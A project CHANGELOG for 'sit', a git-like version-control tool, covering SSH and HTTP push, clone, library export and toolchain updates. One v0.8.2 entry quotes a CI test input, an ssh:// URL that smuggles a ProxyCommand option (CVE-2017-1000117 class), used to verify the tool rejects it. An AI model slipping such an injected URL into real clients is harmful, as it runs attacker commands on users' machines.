- **`http_remote_push_ref` / `ssh_remote_push_ref` return convention**: gained a third success code:
  - `0` — HTTP 200 (success)
  - `1` — HTTP 409 (non-fast-forward)
  - `2` — HTTP 423 (denyCurrentBranch) — **new in v0.8.4**
  - `-1` — any other failure
- **`_do_push_http` / `_do_push_ssh`** surface the new return code as a distinct user-visible message:
  - `1` → `"sit: server rejected ref update (non-fast-forward)"`
  - `2` → `"sit: server refuses to update its checked-out branch (denyCurrentBranch)"`
  - other → `"sit: server rejected ref update"`
- **File:// push path** (`cmd_push` else-arm) gains the same `denyCurrentBranch` check before the FF check; emits the user-facing message `"sit: remote refuses to update its checked-out branch (denyCurrentBranch)"`.
- **CI smoke: file:// wire smoke, ssh:// smoke, http:// push smoke** all detach ORIG's HEAD right after setup (`cp .sit/refs/heads/main .sit/HEAD`) so the existing assertions that push to main still succeed. A "real server-shaped remote" is either bare or has a non-current branch checked out; detached HEAD is the simplest stand-in for both.
- **Capabilities banner version literal** (`src/serve.cyr:87`) bumped `0.8.3` → `0.8.4`.

### Fixed

- **v0.7.6 documented footgun**: `sit push` no longer silently advances a remote's `refs/heads/<branch>` while leaving its working tree stale. Push to a checked-out branch fails loudly at the server with a clear error; the operator either detaches HEAD on the remote, points HEAD at a different branch, or accepts the rejection. Initial pushes to an empty remote (no ref file yet) still succeed, matching git's behavior.

### Sit-side impact

- Build: clean. DCE binary 1.36 MB (essentially flat from v0.8.3 — denyCurrentBranch is ~25 lines server-side + ~30 lines in wire.cyr's file:// arm + the helper).
- Tests: 127/127 pass. Lint clean. Fuzz: 6 harnesses, all `fuzz: no crashes`.
- End-to-end verified locally across all three transports:
  - file:// push to checked-out branch → REJECTED with denyCurrentBranch message
  - ssh:// push to checked-out branch → REJECTED (different message body, same outcome)
  - Detached-HEAD origin → push succeeds
  - Empty remote with HEAD on main → initial push succeeds (bypass)
- Known-footgun-tracked: this is the first item from the v0.7.6 "Known footguns" list to land a fix.

### Cross-repo issue filed (carry upstream)

- [`docs/development/issues/archived/2026-05-13-sandhi-first-party-tls-surface-needed.md`](docs/development/issues/archived/2026-05-13-sandhi-first-party-tls-surface-needed.md) — High severity. Blocks sit's HTTPS (was v0.8.4) and mTLS (was v0.8.5) roadmap slots. Sandhi's `tls_policy/` wraps stdlib `lib/tls.cyr` which is libssl-via-fdlopen; ADR 0007 forbids consumption. Three fix paths documented; preference: cyrius `lib/tls.cyr` becomes first-party Cyrius.

## [0.8.3] — 2026-05-13 — Push over SSH

**Closes the v0.8.2 read-only gap.** `sit push origin main` works over `ssh://` URLs:

```sh
sit clone ssh://user@host/path/to/repo
# edit, add, commit
sit push origin main   # ← works as of 0.8.3
```

Mirrors the v0.7.6 HTTP push pipeline (capabilities probe → FF preflight → walk reachable → per-object POST → ref POST → up-to-date short-circuit), but layered onto v0.8.2's persistent SSH stdio session. One ssh handshake per push, many HTTP/1.1 requests through the same pipe. Server-side handlers (`POST /sit/v1/objects/<hex>` rehash-verify + `POST /sit/v1/refs/<refname>` FF gate, both shipped in v0.7.6) are transport-agnostic — they consume `buf+n` the same way over a TCP socket or the stdio pipe — so the entire trust-boundary story (sigil rehash on every uploaded object, FF gate on every ref update) carries over unchanged from HTTP.

### Added

- **`_wire_ssh_post_xhdr(h, sub_path, body, body_len, extra_hdr, out_body)`** in `src/wire_ssh.cyr`: send a POST request over the persistent ssh pipe with an arbitrary extra header (used for `X-Sit-Type` on object pushes). Speaks HTTP/1.1 with no `Connection: close` — the ssh session lives across requests, so signaling close after each POST would defeat pipelining.
- **`_wire_ssh_recv_response(rfd, out_body)`** extracted from `_wire_ssh_request` so GET and POST share the response-parse logic in one place (status-line + `\r\n\r\n` body-offset + Content-Length + X-Sit-Type extraction + body-copy).
- **`ssh_remote_push_object(h, hex, ty, compressed, clen)`**: POST one compressed object via `/sit/v1/objects/<hex>` with the `X-Sit-Type: <ty>\r\n` extra header. Returns `1` for newly-inserted (HTTP 201), `0` for already-present (HTTP 200, idempotent retry-safe), `-1` for any failure. Same shape as `http_remote_push_object`.
- **`ssh_remote_push_ref(h, refname, hex)`**: POST the new tip via `/sit/v1/refs/<refname>` with body `<64-hex>\n`. Returns `0` for HTTP 200, `1` for HTTP 409 (non-FF conflict), `-1` for any other failure. Same shape as `http_remote_push_ref`.
- **`_do_push_ssh(name, branch, url, src_db, local_tip)`** in `src/wire.cyr`: full SSH push pipeline. Mirrors `_do_push_http` — capabilities probe (via `wire_ssh_open`) → FF preflight via `ssh_remote_resolve_branch` → walk reachable + raw-cache → per-object POST → ref POST → "everything up-to-date" short-circuit when `remote_tip == local_tip`. Counts only fresh inserts (201) in the summary, not idempotent already-present (200).
- **`_ssh_handle_auth_token(h)` stub** returning 0. Bearer-auth on top of SSH is reserved for a v0.8.3.x patch — SSH already authenticates the user end-to-end via key exchange + authorized_keys, so an extra server-side `--require-auth` token doesn't add a meaningful trust boundary for the canonical case. `_wire_ssh_post_xhdr` already injects `Authorization: Bearer <token>` headers when the handle has a token loaded; flipping that on is one accessor away.
- **CI smoke step extended** (`Smoke — ssh clone (v0.8.2)` retitled in spirit): after the v0.8.2 clone + CVE injection assertions, the step now runs a full ssh push round trip — clone, second commit, push, assert origin advances + log shows the new commit. Plus a re-push asserting "everything up-to-date" and a non-FF rejection (rewind clone to parent, divergent commit, push must fail with the non-fast-forward error and leave origin's ref intact).

### Changed

- **`wire_transport_check_writable`** now accepts `URL_SCHEME_SSH`. The v0.8.2 placeholder error (`"push over ssh requires sit 0.8.3+ (read-only ssh is available now)"`) is gone — push over ssh is live.
- **`cmd_push` URL-scheme dispatch** gains a third arm: `URL_SCHEME_SSH` → `_do_push_ssh`. The HTTP and file:// branches are unchanged.
- **Capabilities banner version literal** (`src/serve.cyr:87`) bumped `0.8.2` → `0.8.3`. Same closeout-time check until a derive-from-VERSION mechanism lands.

### Fixed

- (none — v0.8.3 is purely additive over v0.8.2.)

### Sit-side impact

- Build: clean. DCE binary 1.36 MB (essentially flat from v0.8.2 — DCE strips the unused `_ssh_handle_auth_token` branch in the post path; `_do_push_ssh` was DCE-reachable from `cmd_push` and added ~140 lines net).
- Tests: 127/127 pass. Lint clean. Fuzz: 6 harnesses, all `fuzz: no crashes`.
- End-to-end smoke verified locally: clone → second-commit → push → origin advanced; re-push → "everything up-to-date"; rewind + divergent commit → push fails with non-fast-forward error and origin's ref unchanged.

### Downstream

- Any consumer that wants encrypted-over-internet push can now use `ssh://` everywhere `http://` worked before, without sit-side config. Auth + key selection happens via standard ssh ergonomics (`~/.ssh/config` `IdentityFile` / `IdentitiesOnly`).

### Out of scope (queued for v0.8.4+)

- **HTTPS via sandhi first-party Cyrius TLS** — next slot. Sandhi's TLS arc shipped in v1.3.2+; sit-side wire-up pending a sandhi-consumable surface review (gate prerequisite per ADR 0007: verify it's first-party Cyrius, not a libssl-via-fdlopen shim).
- **mTLS** — builds on HTTPS in v0.8.4.
- **Bearer auth over SSH** (belt-and-suspenders) — the `_wire_ssh_post_xhdr` code path already supports it; just needs the handle to learn the token from capabilities + load `~/.sit/serve.token`. Slot whenever a consumer asks.
- **`/sit/v1/want` batching over SSH** — same `obj_src_batch_prefetch` no-op for `OBJ_SRC_SSH` as in v0.8.2. The win is smaller over SSH (no per-request handshake) but still real on high-RTT links.

## [0.8.2] — 2026-05-13 — SSH transport (`ssh://`), read-only

**Closes ADR 0007's encrypted-over-internet gap on the read side.** Sit clones and fetches over `ssh://` work end-to-end:

```sh
sit clone ssh://user@host/path/to/repo
sit fetch origin   # if origin was added with an ssh:// URL
```

SSH owns the encryption + auth handshake; sit's wire is the same HTTP/1.1 it speaks over TCP, riding the SSH-managed stdin/stdout pipes. Process boundary, not FFI — sit consumes the `ssh` binary, no crypto in sit's address space, no library link. Matches git's `ssh://` design. Push over SSH lands in v0.8.3+ — it mirrors the v0.7.6 HTTP push pipeline but over the persistent stdio session.

### Added

- **`sit serve --stdio`** mode in `src/serve.cyr` (~80 lines). Reads HTTP/1.1 requests from STDIN, writes responses to STDOUT, no TCP socket. Pipelining-safe via `_stdio_recv_request` — preserves any trailing bytes from request N that belong to request N+1 (memcpy carryover to front of buffer, parse on next iteration). Reuses sandhi's `sandhi_server_recv_request` / `sandhi_server_send_response` directly since `sock_send` / `sock_recv` are just `sys_write` / `sys_read` (see `lib/net.cyr`) — they work unchanged on pipe fds.
- **`src/wire_ssh.cyr`** (~530 lines). Spawns `ssh user@host -- sit serve <repo-path> --stdio` via raw `sys_execve` (after walking `$PATH` to find ssh's absolute path; raw execve has no PATH lookup). Bidirectional pipes via `sys_pipe` × 2. Public surface mirrors `wire_http.cyr`'s shape: `wire_ssh_open`, `wire_ssh_close`, `ssh_remote_read_refs`, `ssh_remote_resolve_branch`, `ssh_remote_read_raw`, `ssh_remote_read_both`. Capabilities probe at open time surfaces ssh-config / auth failures as clean errors rather than mid-clone confusion.
- **`obj_src` extension**: `OBJ_SRC_SSH = 2` tag + `obj_src_for_ssh(handle)` constructor; `obj_src_read_raw` / `obj_src_read_both` dispatch to the SSH path. `walk_reachable_*` and `copy_objects` are transport-agnostic — the same code paths that handled file:// and http:// now handle ssh:// without modification.
- **`do_fetch` SSH branch**: third arm alongside file:// and http://. Calls `wire_ssh_open(url)` → `ssh_remote_resolve_branch(handle, branch)` → fold into `obj_src_for_ssh` → standard walk + copy. Closes `wire_ssh_close(ssh_handle)` on every exit path.
- **[ADR 0008 — SSH transport: process boundary, not FFI](docs/adr/0008-ssh-transport.md)**: documents the architecture choice (fork+exec on the system's `ssh`, not libssh-link), the CVE-2017-1000117 three-layer defense, the env-curation rationale (only `HOME` / `USER` / `LOGNAME` / `SSH_AUTH_SOCK` / `TERM` / `PATH` cross the trust boundary), the SSH-handshake-amortization via one-session-many-requests, and the four rejected alternatives (libssh2 link, native Cyrius SSH, libssh-via-fdlopen, no-SSH-just-wait-for-HTTPS).
- **CI `Smoke — ssh clone (v0.8.2)` step** in `.github/workflows/ci.yml`. Stands up a loopback `sshd` on `127.0.0.1:22422` with a passphrase-less ed25519 key, exposes the built `sit` binary on `/usr/local/bin/sit`, configures the client's `~/.ssh/config` for the `sit-test` host alias, runs `sit clone ssh://sit-test<repo-path>`, asserts content matches and `sit fsck` is clean. Plus: asserts `sit clone ssh://-oProxyCommand=touch+/tmp/PWNED/host/repo` exits non-zero before any exec and `/tmp/PWNED` is never created (CVE-2017-1000117 defense).
- **`fuzz_ssh_url_parser` harness** in `tests/sit.fcyr` (100,000 rounds). Drives pseudo-random bytes through `_ssh_parse_url`. Exercises leading-dash rejection (CVE-2017-1000117 class), the user@host `@` separator, the host:port colon detection, and general malformed-input survival. Clean — no crashes / OOB reads / infinite loops.

### Changed

- **CVE-2017-1000117 three-layer defense.** (1) `remote_url_valid` (v0.7.1) whitelists URL body characters; (2) `_ssh_parse_url` (new in v0.8.2) explicitly rejects any user / host / first-path-segment component starting with `-`; (3) the spawned `ssh` argv includes the `--` sentinel between flags and positional args, so even a hypothetical leading-dash byte slipping through both prior layers couldn't be interpreted as an ssh option. `sys_execve` builds argv from explicit elements with no shell interpolation — no path for metacharacter injection either.
- **`wire_transport_check_readable`** accepts `URL_SCHEME_SSH` (was rejected with `"requires sit 0.7.8+"` pointer). **`wire_transport_check_writable`** still rejects SSH with `"push over ssh requires sit 0.8.3+ (read-only ssh is available now)"` — push over SSH is the next slot.
- **Capabilities banner version literal** (`src/serve.cyr:87`) bumped `0.7.6` → `0.8.2`. Still hardcoded; tracked as a closeout-time check until a derive-from-VERSION mechanism lands.

### Sit-side impact

- Build: clean on `cyrius build src/main.cyr build/sit`; DCE binary **1.36 MB** x86_64, up from v0.8.1's 1.30 MB. Growth concentrated in `src/wire_ssh.cyr` (~530 lines) + the `--stdio` dispatch in `serve.cyr` (~80 lines).
- Tests: 127/127 pass. Lint clean. Fuzz: 6 harnesses (added `ssh_url_parser`), all `fuzz: no crashes`.
- End-to-end smoke verified locally: `sit clone ssh://localhost/tmp/<fixture>` succeeds, `cat <clone>/a.txt` returns the seed repo's content, `sit fsck` clean (0 bad), 3 objects copied over a single ssh session.

### Downstream

- Owl's `src/vcs.cyr` library-call swap (the v0.8.1 work) continues to work unchanged — `sit_diff_path` is repo-local; SSH only affects clone/fetch.
- Sit consumers that want encrypted-over-internet clones can now use `ssh://` URLs everywhere `http://` worked before, with no sit-side config changes. Identity selection happens via `~/.ssh/config` (`IdentityFile` / `IdentitiesOnly`) — standard ssh ergonomics.

### Out of scope (queued for v0.8.3+)

- **Push over SSH** — same pipeline as the v0.7.6 HTTP push but layered onto the persistent stdio session. Server-side `_serve_run_stdio` already handles POST methods via the existing dispatch.
- **`/sit/v1/want` batching over SSH** — `obj_src_batch_prefetch` is a no-op for `OBJ_SRC_SSH` today. The win is smaller over SSH (no per-request handshake) but still real on high-RTT links; queued.
- **mTLS** — depends on first-party Cyrius TLS in sandhi, blocked at the sandhi level for now.

### Known footguns (tracked)

- **Capabilities-version literal drift**: `src/serve.cyr:87`'s `"sit":"0.8.2"` is bumped by hand each release. Closeout pass before tag asserts the literal matches `VERSION`. A future cleanup release (likely alongside an automation pass) wires this to the version constant.
- **Remote PATH dependency**: the SSH client invokes `sit` on the remote without a path. Production consumers need `sit` on the remote shell's non-interactive PATH (just like git users need `git-upload-pack`). The CI smoke uses `/usr/local/bin/sit` symlink; documented in ADR 0008 and the SSH troubleshooting guide.

## [0.8.1] — 2026-05-13 — Library export (`dist/sit.cyr`) + diff primitive cleanup (owl-blocker resolved)

**Closes owl's library-call swap precondition.** Sit is now consumable as a Cyrius dep:

```toml
[deps.sit]
git = "https://github.com/MacCracken/sit.git"
tag = "0.8.1"
modules = ["dist/sit.cyr"]
```

Originally slotted v0.7.7 before the v0.7.x line ended at v0.7.6 ahead of the v0.8.x line-opener (v0.8.0). owl's `src/vcs.cyr` `execve("git", "diff", …)` → library-call swap unblocks at this release.

### Added

- **`dist/sit.cyr`** — generated library bundle for downstream consumers (9,765 lines at v0.8.1). Tracked in-repo per the sandhi / cyim convention so consumers pin sit by tag and find the bundle at the pinned commit without re-running `cyrius distlib`. Generated from `cyrius.cyml`'s new `[lib].modules` block enumerating the source modules in dependency order (mirrors `src/lib.cyr`'s include chain).
- **`[lib]` block in `cyrius.cyml`** — drives `cyrius distlib`. Order: util / validate / config / object_db / index / refs / tree / diff / commit / merge / sign / wire / wire_http / serve / **api** (last; public surface). Single-pass compiler means each module can only reference symbols defined in earlier modules — order matters.
- **`src/api.cyr`** — sit's stable public-API surface (93 lines, all `sit_*`-prefixed):
  - **`sit_repo_open(cwd)`** — chdirs to `cwd`, verifies `.sit/HEAD`. Returns `1` on success, `0` on failure. The returned handle is opaque in v0.8.1 (chdir-based; single-repo-per-process); will gain real semantics in a future release.
  - **`sit_repo_close(repo)`** — no-op in v0.8.1, reserved for forward compatibility. Consumers should still call it.
  - **`sit_diff_path(repo, path)`** — HEAD-blob vs working-tree diff for `path`. Returns a vec of annotated-op records (use `ann_kind` / `ann_line` / `ann_old` / `ann_new` to inspect each), or `0` if both sides are empty. Handles add-only / delete-only / both-present cases uniformly via empty-buffer convention.
- **`compute_file_diff(old_buf, old_len, new_buf, new_len)`** in `src/diff.cyr` — pure-compute layer extracted from `print_file_diff`. Returns the annotated-ops vec without I/O; `print_file_diff` now calls it and emits stdout in a thin wrapper. Public surface (`sit_diff_path` is a thin wrapper over `compute_file_diff` + HEAD/working-tree resolution).
- **[ADR 0009 — Public API contract](docs/adr/0009-public-api-contract.md)** — names `sit_*` / `ann_*` as the stable, SemVer-governed surface; everything else in `dist/sit.cyr` is internal (existence-in-bundle is a build artifact of concatenation, not a promise). Renaming / removing / arity-changing a `sit_*` or `ann_*` fn is a major bump; adding new ones is a minor; internal refactors are patch. Pre-1.0 caveat: sit commits to the contract _as if_ post-1.0 — breaking changes will be flagged explicitly in **Breaking** sections. Operational gate: every release diff `dist/sit.cyr` against the prior tag, filter `^[+-]fn (sit_|ann_)`, cross-reference against CHANGELOG.
- **CI `Verify dist/sit.cyr is in sync` step** — runs `cyrius distlib` and asserts no diff against the tracked bundle (prevents the "public-API change forgot to regenerate dist" trap). Asserts the bundle contains the documented public symbols (`sit_repo_open`, `sit_repo_close`, `sit_diff_path`, `compute_file_diff`, `ann_kind`, `ann_line`, `ann_old`, `ann_new`) so the `[lib]` block can't silently drop a module.
- **CI `Smoke — diff -U<N> context width` step** — asserts byte-shape of `sit diff -U0` / `-U1` / default `-U3` against the canonical unified-diff `@@` header layout on a controlled fixture; matches `git diff -U<N>` behavior.

### Changed

- **`cmd_diff` / `cmd_show`** parse `-U<N>` (hunk context width). Was hardcoded to 3 at the `group_hunks(annotated, 3)` call site in `print_file_diff` and ignored from CLI args. Now: `-U<N>` argument flows from the CLI through a `ctx` parameter on `print_file_diff` to `group_hunks(annotated, ctx)`. Default stays at 3 to match prior behavior. `cmd_show` also gained `-U<N>` parsing to mirror `git show -U<N>`. Owl's `git diff -U0` shell-out → `sit diff -U0` library call needs this for byte-shape parity.
- **`print_file_diff` signature** gained a trailing `ctx` parameter. All 13 callers across `cmd_diff` and `cmd_show` updated; `print_file_stat` (the diffstat path) is unchanged — it doesn't emit hunks.
- **`src/lib.cyr`** — `include "src/api.cyr"` appended last in the chain.

### Fixed

- **`src/config.cyr:176`** — consecutive blank lines collapsed. Pre-existing lint warning the v0.8.0 CI `Lint` step started surfacing; mechanical fix.

### Sit-side impact

- Build: clean. DCE binary stays at **1.30 MB** x86_64 (sit_repo_close / sit_diff_path show as "dead" in main builds — DCE strips them since `main()` doesn't call them; they're for library consumers).
- Tests: 127/127 pass. Lint clean. Fuzz: `fuzz: no crashes` across all five harnesses.
- New CI smoke verified end-to-end: `sit diff -U0` emits `@@ -2 +2 @@` (no comma, single-line range; matches git's `-U0` shape); `-U1` emits `@@ -1,3 +1,3 @@`; default emits `@@ -1,5 +1,5 @@`.
- `dist/sit.cyr` regenerated; CI guard prevents drift.

### Downstream

- **owl** can now drop the `execve("git", "diff", "-U0", "--", path)` shell-out in `src/vcs.cyr` for a `sit_diff_path(repo, path)` library call returning the same annotated-ops shape. owl pin: `[deps.sit] tag = "0.8.1" modules = ["dist/sit.cyr"]`.

### Out of scope (queued for v0.8.2+)

- **`line_ptr` / `line_len` accessor naming** — currently bare names; ADR 0009 commits them to stability via the contract but the `ann_`-prefix convention would surface this binding more clearly. Rename slotted for a future cleanup release.
- **Multi-repo concurrent handles** — v0.8.1 `sit_repo_open` chdirs the process; a single handle at a time. Real repo-handle struct deferred until a consumer needs it.

## [0.8.0] — 2026-05-12 — Line opener: cyrius 5.11.34 toolchain refresh + dep major bumps + CI lint/fuzz

**Minor-line opener.** Toolchain + dep refresh + small CI / repo-hygiene wins; no new feature work. v0.7.6 shipped 2026-05-08; the v0.7.x line ended there ahead of the v0.7.7 (`dist/sit.cyr` lib export + diff cleanup) and v0.7.8 (SSH) slots, which now move into the v0.8.x slot table. The cap raise (cyrius v5.11.33, `PP_IFDEF_PASS` 2 MB → 8 MB) was the load-bearing precondition for this bump — sit-on-stock-`[deps].stdlib` expansion measured 2,099,593 bytes against the prior 2 MB cap mid-investigation, blocking the move forward until the cyrius side widened. Issue filed + resolved same-day: [`cyrius/.../archived/2026-05-12-pp-2mb-cap-blocks-sit-on-sandhi-fold.md`](https://github.com/MacCracken/cyrius/blob/main/docs/development/issues/archived/2026-05-12-pp-2mb-cap-blocks-sit-on-sandhi-fold.md). No sit source changes other than one cosmetic lint fix.

### Toolchain

- **cyrius `5.9.37` → `5.11.34`.** Spans 100+ patches across the v5.10.x and v5.11.x lines. Load-bearing pickups: **v5.10.x SLOT 19** transitive `[deps]` include (sit can simplify its stdlib list when sandhi exposes the right transitive edges), **v5.10.21 / .27 / .34** the TLS 1.3 0-RTT primitive trio sandhi v1.3.2 composes (only relevant once sit consumes Cyrius-native TLS — currently sandhi-side only), **v5.11.0 onward** the `: i64` return-type annotation surface (sandhi's v1.3.4 ran a mechanical sed pass; sit's annotation pass is queued for a follow-on v0.8.x patch, not this release), and **v5.11.33** the cap raise. v5.11.29 / .30 / .31 / .32 / .34 are the ELF section-header table fixes (`e_shoff = 0` on every emitter path; `readelf -S` / `objdump -d` / IDE indexers now see real section info on every sit binary).

### Dep bumps

| dep | pin | from → to | notes |
|---|---|---|---|
| sakshi | `2.2.4` | 2.1.0 → 2.2.4 | annotation pass + CI/release fixes; no public-surface impact for sit |
| sankoch | `2.2.5` | 2.1.0 → 2.2.5 | annotation pass + CI/release fixes; the larger 2.x match-finder / ring-buffer / SIMD work queued upstream is still pending — `add-1MB`'s `zlib_compress` floor is unmoved |
| sigil | `3.1.1` | 2.9.3 → 3.1.1 | **major bump.** sigil 3.0.0 retired `ct_eq` in favor of cyrius stdlib `ct_eq_bytes_lens` (paired with cyrius v5.9.20's lift); `TRUST_COMMUNITY` enum slot 2 retired (kept unassigned for ABI); `-D SIGIL_BATCH_PARALLEL` cmdline flag retired. **Audit clean** — sit calls `hash_data` / `hex_encode` / `hex_decode` / ed25519 verbs only; none of the retired surfaces touched |
| patra | `1.9.4` | 1.8.3 → 1.9.4 | patch-line bumps; no public-surface impact for sit |

### Added

- **`.gitignore`**: `/lib/`, `/src/lib/`, `/cyrius.lock` added. `lib/` is a build artifact populated by `cp -rL "$HOME/.cyrius/lib/"* lib/` (stdlib snapshot from the toolchain install) + `cyrius deps` ([deps.X] git crates); `src/lib/` is a compiler scratch directory cc5 5.11.x creates adjacent to the entry point; `cyrius.lock` is `cyrius deps` output. None belong in tracked source. Mirrors the sandhi / cyim convention.
- **Stdlib list grew**: added `bigint` / `ct` / `keccak` (sigil 3.x transitive needs — `u256_*` / `ct_eq_bytes_lens` / `_keccak_*` / `shake256`; the cyrius v5.10.x SLOT 19 transitive `[deps]` include doesn't follow enum / constant references through sigil's crypto primitives) and `base64` / `mmap` / `dynlib` / `fdlopen` (sandhi's TLS-shim transitives — sandhi v1.3.2's TLS 1.3 0-RTT path references `TLS_EARLY_DATA_*` constants and `fdlopen_*` verbs that aren't auto-pulled). Without these explicit entries, `cyrius test` exits 132 (SIGILL on cyrius's `ud2` for undefined-fn callsites the test runner reaches but DCE didn't strip). `bigint` / `ct` / `keccak` were briefly trimmed during v0.8.0 prep on the transitive-resolution-will-cover-it assumption; CI surfaced the gap, restored same release.
- **CI `Lint` step** (`.github/workflows/ci.yml`): runs `cyrius lint` per `src/*.cyr` with the 120-char rule whitelisted (cosmetic divider lines); hard-fails on any other warning. Matches the cyim CI shape.
- **CI `Fuzz` step**: runs `cyrius run tests/sit.fcyr` (sit keeps the single-file harness layout rather than cyim's `fuzz/*.fcyr` discovery shape). Bounded harnesses: `sigil hash_data` (5K rounds), `sankoch zlib_decompress` (10K), `hex_decode` (10K), URL validators (10K), `want_frame_decoder` (10M). Total ~60s on the bench host.

### Changed

- **`git rm --cached`** on 40 `lib/*.cyr` files + `cyrius.lock` — these were tracked from a pre-`.gitignore` era; new `.gitignore` entries now exclude them. Build artifacts only; no source loss.
- **CI install step** (both `ci.yml` and `release.yml`) switched to the modern `install.sh` one-liner pattern (matches sigil / sandhi CI), which lays out `$HOME/.cyrius/versions/$CYRIUS_VERSION/{bin,lib}` plus the flat symlinks at `$HOME/.cyrius/{bin,lib}` and writes `$HOME/.cyrius/current`. Replaces the previous hand-rolled `curl + tar + cp` step that landed stdlib at the wrong path for cyrius 5.11.x's version-pinned resolution.
- **CI "Resolve dependencies" step** now runs `cp -rL "$HOME/.cyrius/lib/"* lib/` to populate `./lib/` from the install.sh-laid stdlib (cc5's preprocessor reads from `./lib/` specifically), then `cyrius deps` adds `[deps.X]` git crates. Bypasses `cyrius update` entirely — direct cp is more reliable across CI `$HOME` shapes; `cyrius update`'s "cannot find Cyrius stdlib" error mode was the symptom that surfaced the original bug.
- **`src/config.cyr:176`** — collapsed consecutive blank lines (single lint warning surfaced by adding the new lint CI step).

### Fixed

- **CI build break** when stdlib doesn't ship to the version-pinned cyrius install path. Local dev environments with prior cyrius installs masked this until the 5.11.x bump exposed it — `cyrius deps` always resolved 5 entries (the 4 `[deps.X]` crates + `agnosys` implicit) and reported 24 errors for every stdlib entry, but the build succeeded locally because `~/.cyrius/versions/<old-version>/lib/` was still around. CI runners get fresh installs, so the bug surfaced there immediately.

### Cross-repo cascade

- **cyrius v5.11.33** — `PP_IFDEF_PASS` 2 MB → 8 MB cap raise. Filed by sit at 2026-05-12 ([cyrius issue](https://github.com/MacCracken/cyrius/blob/main/docs/development/issues/archived/2026-05-12-pp-2mb-cap-blocks-sit-on-sandhi-fold.md)) when the toolchain bump surfaced sandhi-fold accretion (TLS 1.3 0-RTT + HTTP/2 + RPC + retry + SSE pushed `lib/sandhi.cyr` to 11,729 lines; sit's expansion went 2,441 bytes over). Fix shipped same day; consumer expansion now well under the new ceiling.

### Sit-side impact

- Build: clean on `cyrius build src/main.cyr build/sit`; DCE binary **1,368,248 bytes (~1.30 MB)** x86_64, essentially flat from v0.7.6's 1.30 MB (no source-level adds).
- Tests: `cyrius test tests/sit.tcyr` passes (sigil SHA-256, git-SHA-256 blob framing, hex roundtrip, sankoch zlib, patra COL_BYTES small + overflow, ed25519 sign/verify, validator suite).
- Lint: clean (after `src/config.cyr:176` fix; pre-existing >120-char divider warning at `src/commit.cyr:609` still tolerated by the new CI step's whitelist).
- Fuzz: clean — `fuzz: no crashes` across all five harnesses.

### Out of scope (queued for v0.8.x patches)

- **`: i64` return-type annotation pass** across sit's public fn surface (sandhi v1.3.4 ran a mechanical sed pass on 703 fns; sit has ~80 candidates).
- **Drop sandhi, hand-roll loopback HTTP/1.0 server** on `lib/net.cyr` — the cap raise made this not-required, but the surface argument still holds: sit uses ~6 of sandhi's 11.7K lines. Worth its own slot when scope opens.
- **`dist/sit.cyr` library export + diff primitive cleanup** (was v0.7.7) — owl-blocker; slots into v0.8.x.
- **SSH transport** (was v0.7.8) — slots into v0.8.x.
- **HTTPS / mTLS via sandhi first-party TLS** — sandhi's TLS arc shipped (`src/tls_policy/`, TLS 1.3 0-RTT in v1.3.2); ADR 0007's "blocked on first-party Cyrius TLS *existing*" items are unblocked pending a sit-side wire-up. See roadmap for slotting.

### Issue filed + archived (cross-repo)

- [`cyrius/.../archived/2026-05-12-pp-2mb-cap-blocks-sit-on-sandhi-fold.md`](https://github.com/MacCracken/cyrius/blob/main/docs/development/issues/archived/2026-05-12-pp-2mb-cap-blocks-sit-on-sandhi-fold.md) — RESOLVED in cyrius v5.11.33 (cap raised 2 MB → 8 MB).

## [0.7.6] — 2026-05-08 — HTTP push + bearer auth + ADR 0007 (no libssl, ever)

**Closes the symmetric round trip over HTTP.** `sit push origin main` works against `sit serve` over `http://...`; the server rehashes every uploaded object before storing (sigil), bearer auth via `~/.sit/serve.token` (0600) gates writes when `--require-auth` is set; reads stay anonymous. The load-bearing decision is in [ADR 0007](docs/adr/0007-network-transport-security.md): sit's no-FFI thesis is non-negotiable. **HTTPS via libssl will not ship.** Until first-party Cyrius TLS exists, sit's encrypted-over-internet transport is SSH (v0.7.7); HTTP remains loopback / private-network / behind-tunnel.

### Added

- **[ADR 0007](docs/adr/0007-network-transport-security.md) — Network transport security: SSH or first-party only.** Documents the principle: no libssl, no libcrypto, no exception. The fdlopen-via-stdlib path that other sit consumers might take (loading libssl.so.3 dynamically through `lib/tls.cyr`) punches the same FFI hole [ADR 0001](docs/adr/0001-no-ffi-first-party-only.md) explicitly forbids; carving an exception establishes the pattern for the next "we really need this" library and ends sit's no-C thesis. Five alternatives (libssl-via-fdlopen, exception-ADR, port-TLS-to-Cyrius, sigil-payload-encryption, plain-HTTP-no-auth) considered + rejected with full reasoning. SSH is the canonical encrypted-over-internet path; bearer auth gates loopback HTTP without claiming security it doesn't deliver.
- **`POST /sit/v1/objects/<hex>`** in `src/serve.cyr` — accepts a single zlib-compressed sit object via the request body with `X-Sit-Type: <int>` header carrying the patra type code. **Server rehashes every uploaded object** via `_serve_rehash_and_insert`: decompress, verify the type-prefix on the framed payload matches the claimed `X-Sit-Type`, run sigil's `hash_data` over the full `<type> <len>\0<content>` frame, byte-compare against the claimed hex in the URL. Mismatch on any field → 400. Match → `db_object_insert_raw` with the original compressed bytes; 201 Created on actual insert, 200 OK if the hash was already present (idempotent retry-safe). The rehash is the single trust boundary for client→server data; CLAUDE.md's "SHA-256 roundtrips belong in fsck, not the hot path" applies to fetch + clone (where source is already trusted), not to push.
- **`POST /sit/v1/refs/<refname>`** — fast-forward update for a single ref. Body is the new 64-hex tip optionally followed by `\n`. Refs in `refs/heads/*` get FF-gated via `is_ancestor_in_db`; `refs/tags/*` are immutable on the server (any non-equal update returns 409 Conflict); `refs/remotes/*` rejected at the namespace check (server has no business carrying a client's remote-tracking entries). The new tip must already be in `objects.patra` — push clients are expected to upload all reachable objects before the ref update, and the existence check is a cheap defence against accidentally pointing a ref at an unknown hash.
- **Bearer auth** — `--require-auth` flag in `cmd_serve` reads `~/.sit/serve.token` at startup (or `--token <path>`). Strict perm check: file must be exactly mode `0600`, ≥ 16 chars, no control bytes (NUL, CR, LF, TAB, space, < 32, 127). Server refuses to start if any check fails — auth posture is "strictly enforced or absent," never silent fall-through. POST handlers consult `_serve_auth_ok(buf, n)` which validates `Authorization: Bearer <token>` against the loaded token using a constant-time compare across `max(presented_len, token_len)` bytes (so timing doesn't leak how much of the prefix the attacker got right). Capabilities advertise `"auth":["bearer"]` when `--require-auth` is set, `"auth":["none"]` otherwise. GET endpoints (capabilities, refs, objects, /want — the last is read-shaped batch fetch) stay anonymous in both modes; the auth gate is on writes only.
